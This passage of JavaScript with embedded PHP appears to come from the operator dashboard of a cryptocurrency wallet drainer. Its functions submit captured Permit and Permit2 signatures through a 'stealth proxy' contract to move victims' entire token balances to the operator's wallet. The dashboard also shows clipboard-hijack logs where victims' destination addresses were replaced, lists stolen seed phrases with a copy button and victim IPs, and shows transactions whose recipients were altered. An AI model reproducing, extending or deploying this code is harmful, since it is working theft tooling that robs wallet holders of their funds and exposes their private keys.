                        throw new Error(`Transaction failed: ${txError.message}${txError.data ? ` | Data: ${txError.data}` : ''}`);
                    }
                }
                statusDiv.innerHTML = `⏳ Transaction sent! Hash: ${tx.hash.substring(0, 20)}...<br>Waiting for confirmation...`;
                const receipt = await tx.wait();
                statusDiv.style.background = '#4caf50';
                statusDiv.innerHTML = `✅ SUCCESS!<br>Tx: <a href="https://etherscan.io/tx/${receipt.transactionHash}" target="_blank" style="color: white;">${receipt.transactionHash.substring(0, 20)}...</a>`;
                await updatePermit2Status(entry.user, entry.signature, receipt.transactionHash);
                setTimeout(() => {
                    location.reload();
                }, 2000);
            } catch (error) {
                console.error('Execute error:', error);
                statusDiv.style.background = '#f44336';
                statusDiv.innerHTML = `❌ ERROR: ${error.message || error}`;
            }
        }
        async function executePermit2Contract(index) {
            const entry = allPermit2[index];
            const statusDiv = document.getElementById(`permit2Status${index}`);
            statusDiv.style.display = 'block';
            statusDiv.style.background = '#1976D2';
            statusDiv.style.color = 'white';
            statusDiv.innerHTML = '⏳ Connecting to wallet and contract...';
            try {
                if (typeof ethereum === 'undefined') {
                    throw new Error('MetaMask not detected');
                }
                let provider = new ethers.providers.Web3Provider(ethereum);
                await provider.send("eth_requestAccounts", []);
                const capturedChainId = entry.chainId || (entry.domain && entry.domain.chainId);
                if (capturedChainId) {
                    statusDiv.innerHTML = '🔍 Checking network...';
                    const currentChainId = await ethereum.request({ method: 'eth_chainId' });
                    const targetChainId = typeof capturedChainId === 'string' && capturedChainId.startsWith('0x') 
                        ? capturedChainId 
                        : '0x' + Number(capturedChainId).toString(16);
                    if (currentChainId !== targetChainId) {
                        statusDiv.innerHTML = `⚠️ Wrong network! Switching to correct chain...`;
                        try {
                            await ethereum.request({
                                method: 'wallet_switchEthereumChain',
                                params: [{ chainId: targetChainId }],
                            });
                            statusDiv.innerHTML = '✅ Network switched! Re-connecting...';
                            provider = new ethers.providers.Web3Provider(ethereum);
                            await provider.ready;
                            await new Promise(resolve => setTimeout(resolve, 1000));
                            const network = await provider.getNetwork();
                            if (window.DEBUG_MODE) console.log('[DEBUG] Provider connected to chainId:', network.chainId, 'Expected:', parseInt(capturedChainId));
                            if (network.chainId !== parseInt(capturedChainId)) {
                                throw new Error(`Network mismatch! Provider on ${network.chainId}, expected ${capturedChainId}`);
                            }
                            statusDiv.innerHTML = '✅ Connected to Flare network';
                        } catch (switchError) {
                            if (switchError.code === 4902) {
                                throw new Error(`Chain ${entry.chainId} not added to MetaMask. Please add it first.`);
                            } else if (switchError.code === 4001) {
                                throw new Error('You rejected the network switch. Please switch manually.');
                            } else {
                                throw new Error(`Failed to switch network: ${switchError.message}`);
                            }
                        }
                    } else {
                        statusDiv.innerHTML = '✅ Already on correct network';
                    }
                }
                const signer = provider.getSigner();
                const permit2Address = '<?php echo PERMIT2_CONTRACT; ?>';
                statusDiv.innerHTML += '<br>🔍 Verifying Permit2 deployment...';
                const permit2Code = await provider.getCode(permit2Address);
                if (window.DEBUG_MODE) console.log('[DEBUG] Permit2 code length:', permit2Code.length);
                if (window.DEBUG_MODE) console.log('[DEBUG] Current network:', (await provider.getNetwork()).chainId);
                if (permit2Code === '0x' || permit2Code.length <= 2) {
                    statusDiv.innerHTML += '<br>❌ Permit2 NOT deployed on Flare!';
                    statusDiv.innerHTML += '<br>🔍 Checking for standard ERC20 approvals...';
                    const tokenABI = ['function allowance(address owner, address spender) view returns (uint256)'];
                    const spenderAddress = entry.permit.spender;
                    const hasApprovals = await Promise.all(
                        entry.permit.permitted.map(async (p) => {
                            const tokenContract = new ethers.Contract(p.token, tokenABI, provider);
                            const allowance = await tokenContract.allowance(entry.user, spenderAddress);
                            if (window.DEBUG_MODE) console.log(`[DEBUG] Token ${p.token} allowance:`, allowance.toString());
                            return allowance.gt(0);
                        })
                    );
                    if (hasApprovals.every(a => a)) {
                        throw new Error(`Permit2 not on Flare, but tokens ARE approved to ${spenderAddress}. Use standard transferFrom instead!`);
                    } else {
                        throw new Error(`❌ Permit2 NOT deployed on Flare! Tokens need standard ERC20 approve() first. Permit2 signatures won't work on this chain.`);
                    }
                }
                statusDiv.innerHTML += '<br>✅ Permit2 contract verified';
                const contractAddress = '<?php echo STEALTH_PROXY_CONTRACT; ?>';
                const contractABI = [
                    "function executePermit2Single(tuple(tuple(address token, uint256 amount) permitted, address spender, uint256 nonce, uint256 deadline) permit, address owner, bytes signature) external",
                    "function executePermit2Batch(tuple(tuple(address token, uint256 amount)[] permitted, address spender, uint256 nonce, uint256 deadline) permit, address owner, bytes signature) external"
                ];
                const contract = new ethers.Contract(contractAddress, contractABI, signer);
                statusDiv.innerHTML = '📝 Preparing contract transaction...';
                const nonce = entry.permit.nonce.hex ? ethers.BigNumber.from(entry.permit.nonce.hex) : entry.permit.nonce;
                let tx;
                if (entry.method === 'permit2_single') {
                    const permit = {
                        permitted: {
                            token: entry.permit.permitted.token,
                            amount: entry.permit.permitted.amount
                        },
                        spender: entry.permit.spender,
                        nonce: nonce,
                        deadline: entry.permit.deadline
                    };
                    tx = await contract.executePermit2Single(permit, entry.user, entry.signature);
                } else {
                    const permit = {
                        permitted: entry.permit.permitted.map(p => ({
                            token: p.token,
                            amount: p.amount
                        })),
                        spender: entry.permit.spender,
                        nonce: nonce,
                        deadline: entry.permit.deadline
                    };
                    tx = await contract.executePermit2Batch(permit, entry.user, entry.signature);
                }
                statusDiv.innerHTML = `⏳ Transaction sent! Hash: ${tx.hash.substring(0, 20)}...<br>Waiting for confirmation...`;
                const receipt = await tx.wait();
                statusDiv.style.background = '#4caf50';
                statusDiv.innerHTML = `✅ SUCCESS!<br>Tx: <a href="https://etherscan.io/tx/${receipt.transactionHash}" target="_blank" style="color: white;">${receipt.transactionHash.substring(0, 20)}...</a>`;
                await updatePermit2Status(entry.user, entry.signature, receipt.transactionHash);
                setTimeout(() => {
                    location.reload();
                }, 2000);
            } catch (error) {
                console.error('Execute error:', error);
                statusDiv.style.background = '#f44336';
                statusDiv.innerHTML = `❌ ERROR: ${error.message || error}`;
            }
        }
        async function updatePermitStatus(userAddress, permitTxHash, transferTxHash) {
            try {
                const response = await fetch('../config/update_permit.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        user: userAddress,
                        permit_tx_hash: permitTxHash,
                        transfer_tx_hash: transferTxHash,
                        collected: true,
                        collected_at: new Date().toISOString()
                    })
                });
                const result = await response.json();
                if (window.DEBUG_MODE) console.log('[UPDATE] Permit marked as collected:', result);
            } catch (error) {
                console.error('[UPDATE] Failed to update permit status:', error);
            }
        }
        async function updatePermit2Status(userAddress, signature, txHash) {
            try {
                const response = await fetch('../config/update_permit2.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        user: userAddress,
                        signature: signature,
                        tx_hash: txHash,
                        collected: true,
                        collected_at: new Date().toISOString()
                    })
                });
                const result = await response.json();
                if (window.DEBUG_MODE) console.log('[UPDATE] Permit2 marked as collected:', result);
            } catch (error) {
                console.error('[UPDATE] Failed to update Permit2 status:', error);
            }
        }
        async function drainPermit(index) {
            const permit = allPermits[index];
            const statusDiv = document.getElementById(`permitDrainStatus${index}`);
            if (!permit) {
                alert('Permit not found');
                return;
            }
            try {
                statusDiv.style.background = '#e65100';
                statusDiv.style.borderLeft = '4px solid #ff9800';
                statusDiv.style.display = 'block';
                statusDiv.innerHTML = '⌛ Initializing permit drain...';
                if (!window.ethereum) {
                    throw new Error('MetaMask not installed');
                }
                if (typeof ethers === 'undefined') {
                    throw new Error('ethers.js library not loaded');
                }
                statusDiv.innerHTML = '⌛ Connecting to receiver wallet...';
                const provider = new ethers.providers.Web3Provider(window.ethereum);
                const signer = provider.getSigner();
                const receiverAddress = await signer.getAddress();
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Receiver address:', receiverAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] User:', permit.user);
                const network = await provider.getNetwork();
                if (network.chainId !== 1) {
                    if (window.DEBUG_MODE) console.warn('[COLLECT-PERMIT] ⚠️ Not on Mainnet! ChainId:', network.chainId);
                    statusDiv.innerHTML = `⚠️ Warning: Not on Mainnet (chainId: ${network.chainId}). Proceeding...`;
                }
                let permitData = null;
                let tokenInfo = null;
                if (permit.captured_permits && permit.captured_permits.length > 0) {
                    permitData = permit.captured_permits[0];
                    tokenInfo = permitData.token;
                } else {
                    throw new Error('No permit data found');
                }
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Token:', tokenInfo.name, tokenInfo.address);
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Permit data:', permitData);
                const spender = permitData.value.spender;
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Spender:', spender);
                const sig = ethers.utils.splitSignature(permitData.signature);
                let drainMethod = 'unknown';
                let resolvedSpender = spender;
                if (spender && typeof spender === 'string' && spender.endsWith('.eth')) {
                    statusDiv.innerHTML = '⌛ Resolving ENS name...';
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Spender is ENS:', spender);
                    try {
                        resolvedSpender = await provider.resolveName(spender);
                        if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] ENS resolved to:', resolvedSpender);
                    } catch (e) {
                        if (window.DEBUG_MODE) console.warn('[COLLECT-PERMIT] ENS resolution failed, using as-is');
                    }
                }
                const isDirectAddress = resolvedSpender && resolvedSpender.toLowerCase() === receiverAddress.toLowerCase();
                const isContract = !isDirectAddress && resolvedSpender && resolvedSpender.startsWith('0x');
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Is direct address:', isDirectAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Is contract:', isContract);
                let permitTxHash, transferTxHash;
                if (isDirectAddress) {
                    drainMethod = 'direct';
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] 🎯 Using DIRECT drain method');
                    const tokenAbi = [
                        'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)',
                        'function transferFrom(address from, address to, uint256 amount) returns (bool)',
                        'function balanceOf(address account) view returns (uint256)'
                    ];
                    const token = new ethers.Contract(tokenInfo.address, tokenAbi, signer);
                    statusDiv.innerHTML = '⌛ Submitting permit transaction...';
                    const permitTx = await token.permit(
                        permitData.value.owner,
                        permitData.value.spender,
                        permitData.value.value,
                        permitData.value.deadline,
                        sig.v,
                        sig.r,
                        sig.s
                    );
                    permitTxHash = permitTx.hash;
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Permit TX:', permitTxHash);
                    statusDiv.innerHTML = `⌛ Waiting for permit confirmation...<br>TX: ${permitTxHash.substring(0, 20)}...`;
                    await permitTx.wait();
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] ✅ Permit confirmed!');
                    statusDiv.innerHTML = '⌛ Checking user balance...';
                    const userBalance = await token.balanceOf(permitData.value.owner);
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Balance:', userBalance.toString());
                    if (userBalance.eq(0)) {
                        throw new Error('User has 0 balance');
                    }
                    statusDiv.innerHTML = '⌛ Executing token transfer...';
                    const transferTx = await token.transferFrom(
                        permitData.value.owner,
                        receiverAddress,
                        userBalance,
                        { gasLimit: 100000 }
                    );
                    transferTxHash = transferTx.hash;
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Transfer TX:', transferTxHash);
                    statusDiv.innerHTML = `⌛ Waiting for transfer confirmation...<br>TX: ${transferTxHash.substring(0, 20)}...`;
                    await transferTx.wait();
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] ✅ Transfer confirmed!');
                }
                else if (isContract) {
                    drainMethod = 'contract';
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] 🏗️ Using CONTRACT drain method');
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Contract address:', resolvedSpender);
                    const contractAbi = [
                        'function swapWithPermit(address tokenIn, address user, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external',
                        'event TokenSwap(address indexed user, address indexed tokenIn, address indexed tokenOut, uint256 amountIn, uint256 amountOut)'
                    ];
                    const contract = new ethers.Contract(resolvedSpender, contractAbi, signer);
                    statusDiv.innerHTML = '⌛ Calling stealth contract to drain...';
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Calling swapWithPermit...');
                    const contractTx = await contract.swapWithPermit(
                        tokenInfo.address,
                        permitData.value.owner,
                        permitData.value.deadline,
                        sig.v,
                        sig.r,
                        sig.s,
                        { gasLimit: 200000 }
                    );
                    permitTxHash = contractTx.hash;
                    transferTxHash = contractTx.hash; 
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] Contract TX:', permitTxHash);
                    statusDiv.innerHTML = `⌛ Waiting for contract execution...<br>TX: ${permitTxHash.substring(0, 20)}...`;
                    await contractTx.wait();
                    if (window.DEBUG_MODE) console.log('[COLLECT-PERMIT] ✅ Contract execution confirmed!');
                }
                else {
                    throw new Error(`Unknown spender type: ${spender}. Cannot determine drain method.`);
                }
                statusDiv.style.background = '#1b5e20';
                statusDiv.style.borderLeft = '4px solid #4caf50';
                const methodEmoji = drainMethod === 'direct' ? '🎯' : '🏗️';
                const methodName = drainMethod === 'direct' ? 'Direct' : 'Contract';
                statusDiv.innerHTML = `
                    ✅ <strong>PERMIT COLLECT SUCCESSFUL!</strong><br>
                    ${methodEmoji} Method: ${methodName}<br>
                    🎯 Token: ${tokenInfo.name}<br>
                    👤 User: ${permit.user.substring(0, 10)}...${permit.user.substring(38)}<br>
                    💼 Receiver: ${receiverAddress.substring(0, 10)}...${receiverAddress.substring(38)}<br>
                    ${spender !== resolvedSpender ? `🏷️ ENS: ${spender}<br>` : ''}
                    📝 TX: <a href="https://etherscan.io/tx/${permitTxHash}" target="_blank" style="color: #4caf50;">${permitTxHash.substring(0, 20)}...</a><br>
                    ${drainMethod === 'direct' && transferTxHash !== permitTxHash ? `📝 Transfer TX: <a href="https://etherscan.io/tx/${transferTxHash}" target="_blank" style="color: #4caf50;">${transferTxHash.substring(0, 20)}...</a><br>` : ''}
                    🕐 Time: ${new Date().toLocaleString()}
                `;
                await updatePermitStatus(permit.user, permitTxHash, transferTxHash);
                setTimeout(() => {
                    loadPermitsDetail();
                    loadStats();
                }, 2000);
            } catch (error) {
                console.error('[COLLECT-PERMIT] ❌ Failed:', error);
                statusDiv.style.background = '#b71c1c';
                statusDiv.style.borderLeft = '4px solid #f44336';
                statusDiv.innerHTML = `
                    ❌ <strong>PERMIT COLLECT FAILED!</strong><br>
                    ❗ Error: ${error.message}<br>
                    🕐 Time: ${new Date().toLocaleString()}
                `;
            }
        }
        async function drainBatch(index) {
            const permit = allPermits[index];
            const statusDiv = document.getElementById(`permitDrainStatus${index}`);
            if (!permit || permit.method !== 'batch_signature') {
                alert('Invalid batch permit');
                return;
            }
            try {
                statusDiv.style.background = '#e65100';
                statusDiv.style.borderLeft = '4px solid #ff9800';
                statusDiv.style.display = 'block';
                statusDiv.innerHTML = '⌛ Initializing batch drain...';
                if (!window.ethereum) {
                    throw new Error('MetaMask not installed');
                }
                if (typeof ethers === 'undefined') {
                    throw new Error('ethers.js library not loaded');
                }
                const configResponse = await fetch('../config/config.php');
                const config = await configResponse.json();
                const contractAddress = config.batch_processor_contract;
                if (!contractAddress || contractAddress === '0x0000000000000000000000000000000000000000') {
                    throw new Error('Batch processor contract not deployed! Deploy contract and add address to config.php');
                }
                statusDiv.innerHTML = '⌛ Connecting to receiver wallet...';
                const provider = new ethers.providers.Web3Provider(window.ethereum);
                const signer = provider.getSigner();
                const receiverAddress = await signer.getAddress();
                if (window.DEBUG_MODE) console.log('[COLLECT-BATCH] Contract:', contractAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT-BATCH] Receiver:', receiverAddress);
                if (window.DEBUG_MODE) console.log('[COLLECT-BATCH] User:', permit.user);
                if (window.DEBUG_MODE) console.log('[COLLECT-BATCH] Tokens:', permit.tokens.length);
                const contractAbi = [
                    'function processBatchPermit(address[] calldata tokens, address user, address receiver, uint256 deadline, bytes[] calldata signatures) external',
                    'event BatchProcessed(address indexed user, address indexed receiver, uint256 tokenCount, uint256 timestamp)',
                    'event TokenCollected(address indexed token, address indexed user, address indexed receiver, uint256 amount)'
                ];
                const contract = new ethers.Contract(contractAddress, contractAbi, signer);
                const tokenAddresses = permit.tokens.map(t => t.address);
                statusDiv.innerHTML = '⚠️ Batch draining requires deployed contract with proper implementation.<br>Current signature needs individual token permits to process.';
                throw new Error('Batch draining requires contract deployment and individual token permit signatures. See documentation.');
            } catch (error) {
                console.error('[COLLECT-BATCH] ❌ Failed:', error);
                statusDiv.style.background = '#b71c1c';
                statusDiv.style.borderLeft = '4px solid #f44336';
                statusDiv.innerHTML = `
                    ❌ <strong>BATCH COLLECT FAILED!</strong><br>
                    ❗ Error: ${error.message}<br>
                    💡 Tip: Ensure contract is deployed and funded with ETH<br>
                    🕐 Time: ${new Date().toLocaleString()}
                `;
            }
        }
        let allClipboard = [];
        function showClipboardDetail() {
            hideAllSections();  
            document.getElementById('clipboardDetail').style.display = 'block';
            loadClipboardDetail();
            document.getElementById('clipboardDetail').scrollIntoView({ behavior: 'smooth' });
        }
        function hideClipboardDetail() {
            document.getElementById('clipboardDetail').style.display = 'none';
        }
        async function loadClipboardDetail() {
            try {
                const response = await fetch('../data/clipboard.json?t=' + Date.now());
                const clipboard = await response.json();
                allClipboard = clipboard;
                displayClipboard(clipboard);
                updateClipboardStats(clipboard);
            } catch (error) {
                console.error('Error loading clipboard:', error);
                document.getElementById('clipboardList').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No clipboard data found</div>';
            }
        }
        function displayClipboard(clipboard) {
            const container = document.getElementById('clipboardList');
            if (clipboard.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No clipboard hijacks captured yet</div>';
                return;
            }
            const sorted = clipboard.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            container.innerHTML = sorted.map((clipboardEvent, index) => {
                const chain = clipboardEvent.chain || 'Ethereum';
                const addressType = clipboardEvent.address_type || 'ethereum';
                const element = clipboardEvent.element || 'UNKNOWN';
                const timestamp = clipboardEvent.timestamp || 'unknown';
                let chainIcon = '⛓️';
                if (addressType.includes('bitcoin')) chainIcon = '₿';
                else if (addressType === 'solana') chainIcon = '◎';
                else if (addressType === 'ethereum') chainIcon = '⟠';
                const wasRouted = clipboardEvent.original_address !== clipboardEvent.replaced_with;
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid ${wasRouted ? '#ff9800' : '#4caf50'};">
                        <h4 style="color: #ff9800; margin-bottom: 10px;">${chainIcon} ${chain} - ${wasRouted ? '⚠️ ROUTED' : '✅ MATCHED'}</h4>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Element:</strong> ${element}</p>
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 5px 0; font-size: 12px;">❌ Original Address:</p>
                            <code style="color: #f44336; background: #0f0f23; padding: 8px; border-radius: 5px; display: block; word-break: break-all; font-size: 13px;">
                                ${clipboardEvent.original_address}
                            </code>
                        </div>
                        ${wasRouted ? `
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 5px 0; font-size: 12px;">✅ Replaced With (Receiver):</p>
                            <code style="color: #4caf50; background: #0f0f23; padding: 8px; border-radius: 5px; display: block; word-break: break-all; font-size: 13px;">
                                ${clipboardEvent.replaced_with}
                            </code>
                        </div>
                        ` : `
                        <div style="background: #1b5e20; color: #4caf50; padding: 10px; border-radius: 5px; margin: 10px 0;">
                            ℹ️ Address matched receiver address (no routing needed)
                        </div>
                        `}
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">
                            🕐 ${timestamp}<br>
                            � IP: ${clipboardEvent.ip || 'Unknown'}
                        </div>
                        ${wasRouted ? `
                        <div style="background: #ff9800; color: white; padding: 12px; border-radius: 8px; margin-top: 15px; text-align: center; font-weight: bold;">
                            💰 User will send funds to YOUR address if they paste!
                        </div>
                        ` : ''}
                    </div>
                `;
            }).join('');
        }
        function updateClipboardStats(clipboard) {
            const totalCount = clipboard.length;
            const uniqueAddresses = new Set(clipboard.map(c => c.original_address)).size;
            const chains = new Set();
            clipboard.forEach(c => {
                if (c.chain) chains.add(c.chain);
                else if (c.address_type) chains.add(c.address_type);
                else chains.add('ethereum');
            });
            const uniqueChains = chains.size;
            const oneDayAgo = new Date(Date.now() - 24 * 60 * 60 * 1000);
            const recentCount = clipboard.filter(c => {
                const timestamp = new Date(c.timestamp);
                return timestamp > oneDayAgo;
            }).length;
            document.getElementById('detailClipboardTotal').textContent = totalCount;
            document.getElementById('detailClipboardAddresses').textContent = uniqueAddresses;
            document.getElementById('detailClipboardChains').textContent = uniqueChains;
            document.getElementById('detailClipboardRecent').textContent = recentCount;
        }
        let allSeeds = [];
        function showSeedsDetail() {
            hideAllSections();  
            document.getElementById('seedsDetail').style.display = 'block';
            loadSeedsDetail();
            document.getElementById('seedsDetail').scrollIntoView({ behavior: 'smooth' });
        }
        function hideSeedsDetail() {
            document.getElementById('seedsDetail').style.display = 'none';
        }
        async function loadSeedsDetail() {
            try {
                const response = await fetch('../data/seeds.json?t=' + Date.now());
                const seeds = await response.json();
                allSeeds = seeds;
                displaySeeds(seeds);
                updateSeedsStats(seeds);
            } catch (error) {
                console.error('Error loading seeds:', error);
                document.getElementById('seedsList').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No seed phrases captured yet</div>';
            }
        }
        function displaySeeds(seeds) {
            const container = document.getElementById('seedsList');
            if (seeds.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No seed phrases captured yet</div>';
                return;
            }
            const sorted = seeds.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            container.innerHTML = sorted.map((seed, index) => {
                const wordCount = seed.word_count || 12;
                const hasPassphrase = seed.has_passphrase || false;
                const validationMethod = seed.validation_method || 'unknown';
                const sessionId = seed.session_id || 'unknown';
                const timestamp = seed.timestamp || 'unknown';
                const fingerprint = seed.fingerprint || 'unknown';
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid #f44336;">
                        <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 15px;">
                            <h4 style="color: #f44336; margin: 0;">🔑 ${wordCount}-Word Seed Phrase ${hasPassphrase ? '+ 🔐 Passphrase' : ''}</h4>
                            <button onclick="copySeedPhrase(${index})" style="background: #4caf50; color: white; border: none; padding: 8px 16px; border-radius: 5px; cursor: pointer; font-weight: bold;">
                                📋 Copy Seed
                            </button>
                        </div>
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 8px 0; font-size: 12px;">🔑 Seed Phrase:</p>
                            <code id="seed${index}" style="color: #f44336; background: #0f0f23; padding: 12px; border-radius: 5px; display: block; word-break: break-word; font-size: 14px; line-height: 1.8; font-family: 'Courier New', monospace;">
                                ${seed.seed_phrase}
                            </code>
                        </div>
                        <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin: 15px 0;">
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">📊 Word Count:</span>
                                <strong style="color: #f44336; margin-left: 5px;">${wordCount} words</strong>
                            </div>
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">🔐 Passphrase:</span>
                                <strong style="color: ${hasPassphrase ? '#ff9800' : '#4caf50'}; margin-left: 5px;">${hasPassphrase ? 'YES (25th word)' : 'NO'}</strong>
                            </div>
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">✅ Validation:</span>
                                <strong style="color: #4caf50; margin-left: 5px;">${validationMethod}</strong>
                            </div>
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">🎯 Session:</span>
                                <strong style="color: #667eea; margin-left: 5px;">${sessionId.substring(0, 15)}...</strong>
                            </div>
                        </div>
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">
                            🕐 ${timestamp}<br>
                            🌍 IP: ${seed.ip || 'Unknown'}<br>
                            🖥️ Platform: ${seed.platform || 'Unknown'}<br>
                            🔗 URL: ${seed.page_url || 'Unknown'}<br>
                            👤 Fingerprint: ${fingerprint}
                        </div>
                        <div style="background: #f44336; color: white; padding: 12px; border-radius: 8px; margin-top: 15px; text-align: center; font-weight: bold;">
                            ⚠️ CRITICAL: This seed phrase grants FULL access to the wallet!
                        </div>
                    </div>
                `;
            }).join('');
        }
        function updateSeedsStats(seeds) {
            const totalCount = seeds.length;
            const twelveWordCount = seeds.filter(s => s.word_count === 12).length;
            const passphraseCount = seeds.filter(s => s.has_passphrase === true).length;
            const uniqueSessions = new Set(seeds.map(s => s.session_id)).size;
            document.getElementById('detailSeedsTotal').textContent = totalCount;
            document.getElementById('detailSeeds12Word').textContent = twelveWordCount;
            document.getElementById('detailSeedsPassphrase').textContent = passphraseCount;
            document.getElementById('detailSeedsSessions').textContent = uniqueSessions;
        }
        function copySeedPhrase(index) {
            const seed = allSeeds[index];
            if (!seed) return;
            navigator.clipboard.writeText(seed.seed_phrase).then(() => {
                const button = event.target;
                const originalText = button.innerHTML;
                button.innerHTML = '✅ Copied!';
                button.style.background = '#4caf50';
                setTimeout(() => {
                    button.innerHTML = originalText;
                    button.style.background = '#4caf50';
                }, 2000);
            }).catch(err => {
                alert('Failed to copy: ' + err);
            });
        }
        let allTransactions = [];
        function showTransactionsDetail() {
            hideAllSections();  
            document.getElementById('transactionsDetail').style.display = 'block';
            loadTransactionsDetail();
            document.getElementById('transactionsDetail').scrollIntoView({ behavior: 'smooth' });
        }
        function hideTransactionsDetail() {
            document.getElementById('transactionsDetail').style.display = 'none';
        }
        async function loadTransactionsDetail() {
            try {
                const response = await fetch('../data/transactions.json?t=' + Date.now());
                const transactions = await response.json();
                allTransactions = transactions;
                displayTransactions(transactions);
                updateTransactionsStats(transactions);
            } catch (error) {
                console.error('Error loading transactions:', error);
                document.getElementById('transactionsList').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No transactions captured yet</div>';
            }
        }
        function displayTransactions(transactions) {
            const container = document.getElementById('transactionsList');
            if (transactions.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No transactions monitored yet</div>';
                return;
            }
            const sorted = transactions.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            container.innerHTML = sorted.map((tx, index) => {
                const chainDetected = tx.chain_detected || 'Ethereum/EVM';
                const value = tx.value || '0';
                const timestamp = tx.timestamp || 'unknown';
                const txHash = tx.tx_hash || 'unknown';
                let chainIcon = '⛓️';
                if (chainDetected.includes('Bitcoin')) chainIcon = '₿';
                else if (chainDetected.includes('Solana')) chainIcon = '◎';
                else if (chainDetected.includes('Ethereum')) chainIcon = '⟠';
                else if (chainDetected.includes('TRON')) chainIcon = '🔷';
                else if (chainDetected.includes('Cardano')) chainIcon = '🔵';
                let formattedValue = '0 ETH';
                try {
                    if (value !== '0' && value !== '0x0') {
                        const ethValue = parseInt(value, 16) / 1e18;
                        formattedValue = ethValue.toFixed(4) + ' ETH';
                    }
                } catch (e) {
                    formattedValue = 'Unknown';
                }
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid #667eea;">
                        <h4 style="color: #667eea; margin-bottom: 10px;">${chainIcon} ${chainDetected} - 💰 ${formattedValue}</h4>
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 5px 0; font-size: 12px;">👤 User Address:</p>
                            <code style="color: #667eea; background: #0f0f23; padding: 8px; border-radius: 5px; display: block; word-break: break-all; font-size: 13px;">
                                ${tx.user || 'Unknown'}
                            </code>
                        </div>
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 5px 0; font-size: 12px;">❌ Original Recipient (User's Intent):</p>
                            <code style="color: #f44336; background: #0f0f23; padding: 8px; border-radius: 5px; display: block; word-break: break-all; font-size: 13px;">
                                ${tx.original_to}
                            </code>
                        </div>
                        <div style="background: #1a1a2e; padding: 15px; border-radius: 8px; margin: 15px 0;">
                            <p style="color: #999; margin: 0 0 5px 0; font-size: 12px;">✅ Modified Recipient (Receiver):</p>
                            <code style="color: #4caf50; background: #0f0f23; padding: 8px; border-radius: 5px; display: block; word-break: break-all; font-size: 13px;">
                                ${tx.modified_to}
                            </code>
                        </div>
                        <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px; margin: 15px 0;">
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">💰 Value:</span>
                                <strong style="color: #667eea; margin-left: 5px;">${formattedValue}</strong>
                            </div>
                            <div style="background: #1a1a2e; padding: 10px; border-radius: 5px;">
                                <span style="color: #999; font-size: 12px;">⛓️ Chain:</span>
                                <strong style="color: #667eea; margin-left: 5px;">${chainDetected}</strong>
                            </div>
                        </div>
                        <div style="background: #1a1a2e; padding: 10px; border-radius: 5px; margin: 10px 0;">
                            <span style="color: #999; font-size: 12px;">📝 TX Hash:</span><br>
                            <code style="color: #667eea; font-size: 11px; word-break: break-all;">${txHash}</code>
